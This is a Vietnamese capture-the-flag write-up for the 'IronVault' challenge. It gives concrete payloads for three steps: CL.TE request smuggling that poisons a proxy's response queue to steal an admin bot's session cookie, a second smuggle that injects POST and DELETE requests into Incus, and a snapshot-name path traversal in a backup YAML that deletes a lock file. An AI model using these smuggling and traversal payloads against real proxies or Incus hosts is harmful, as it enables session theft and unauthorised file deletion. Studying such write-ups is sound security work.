# IronVault — Writeup

## Tóm tắt

Challenge gồm proxy Vibe.d, app Express, Incus 7.5.1 và admin bot.

Chain khai thác:

1. CL.TE trên proxy → app làm lệch response queue và lấy admin session của bot.
2. CL.TE lần hai trên proxy → Incus để smuggle POST/DELETE dù route /vault chỉ rewrite GET/HEAD.
3. Import custom-volume backup với snapshot name path traversal.
4. Xóa volume để xóa nhầm custom-snapshots/.lock.
5. Dùng session admin gọi /flag.

## 1. Recon

Trong app.d:

~~~d
if (path.startsWith("/vault/")) {
    if (req.method == HTTPMethod.GET || req.method == HTTPMethod.HEAD)
        req.requestURI = path["/vault".length .. $];
    toIncus(req, res);
    return;
}
~~~

GET /vault/1.0 được đổi thành GET /1.0. POST hoặc DELETE vẫn giữ URI /vault/... và nhận 404 nếu gửi trực tiếp.

App kiểm tra seal bằng:

~~~js
const pool = fs.readFileSync(POOL_NAME_FILE, "utf8").trim();
const root = POOLS_DIR + "/" + pool;
return fs.existsSync(root + "/custom-snapshots/.lock");
~~~

Nếu lock còn tồn tại thì /flag trả 423 Locked.

## 2. CL.TE lấy cookie bot

Gửi request mồi tới app:

~~~http
GET /x HTTP/1.1
Host: x
Transfer-Encoding: Chunked
Connection: keep-alive

<chunk whose decoded bytes are>
0\r\n\r\n
GET /login HTTP/1.1
Host: x
~~~

Node xử lý 0\r\n là kết thúc body của /x rồi parse GET /login như request kế tiếp trên cùng upstream connection.

Bot thực hiện:

~~~text
GET  /login
POST /login
GET  /admin/flag
~~~

Response queue bị lệch:

- Bot GET /login nhận login page đã bị smuggle.
- POST /login vẫn được app xử lý và tạo admin session.
- Response 302 kèm Set-Cookie bị giữ trong queue.

Sau khi payload page báo bot đã submit form, gửi GET /healthz. Response pickup chứa:

~~~http
HTTP/1.1 302 Found
Location: /admin/flag
Set-Cookie: connect.sid=s%3A...
~~~

## 3. Smuggle request vào Incus

Áp dụng CL.TE trên connection proxy → Incus.

Request ngoài:

~~~http
POST /vault/x HTTP/1.1
Host: x
Transfer-Encoding: Chunked
~~~

Body chứa request thật:

~~~http
0\r\n\r\n
POST /1.0/storage-pools/<pool>/volumes/custom HTTP/1.1
Host: x
Content-Type: application/octet-stream
X-Incus-name: pocvolx
Content-Length: <tar-size>

<backup tar>
~~~

Request đầu tiên /vault/x trả 404, nhưng Incus parse request smuggled với path /1.0/... và bắt đầu restore custom volume.

## 4. Path traversal trong backup

Index YAML có top-level snapshot hợp lệ:

~~~yaml
snapshots:
  - snap0
~~~

Nhưng snapshot trong config dùng tên traversal:

~~~yaml
name: pocvolx
backend: dir
pool: <pool>
type: custom
optimized: false
optimized_header: false
snapshots:
  - snap0
config:
  volume:
    name: pocvolx
    type: custom
    content_type: filesystem
    config: {}
  volume_snapshots:
    - name: pocvolx/../../custom-snapshots/.lock
      description: traversal
      config: {}
~~~

Incus 7.5.1 validate danh sách snapshots top-level nhưng không đối chiếu tên trong config.volume_snapshots.

Database record trở thành:

~~~text
pocvolx/../../custom-snapshots/.lock
~~~

Khi driver dir dựng path bằng filepath.Join, tên này resolve về:

~~~text
<pool-root>/custom-snapshots/.lock
~~~

Sau khi restore xong, smuggle DELETE:

~~~http
0\r\n\r\n
DELETE /1.0/storage-pools/<pool>/volumes/custom/pocvolx HTTP/1.1
Host: x
~~~

Xóa volume khiến Incus xóa snapshot record và gọi RemoveAll trên path traversal. File .lock bị xóa, app chuyển sang unsealed.

## 5. Lấy flag

Dùng cookie đã pickup:

~~~bash
curl -i http://127.0.0.1:8890/flag \
  -H 'Cookie: connect.sid=s%3A<captured-session>'
~~~

Kết quả đã kiểm chứng trên instance local:

~~~text
HTTP/1.1 200 OK
bi0sctf{fake_flag_for_testing}
~~~

## 6. Kết luận

Các lỗi cần ghép:

- CL.TE response queue poisoning ở proxy → app.
- CL.TE request smuggling ở proxy → Incus.
- Path traversal trong snapshot name của custom-volume backup.
- /flag trả toàn bộ flag sau khi có admin session và lock bị xóa.

Gửi POST/DELETE /vault trực tiếp không được vì app.d chỉ rewrite GET/HEAD. Điểm mấu chốt là smuggle request thật với path /1.0/... vào kết nối upstream.

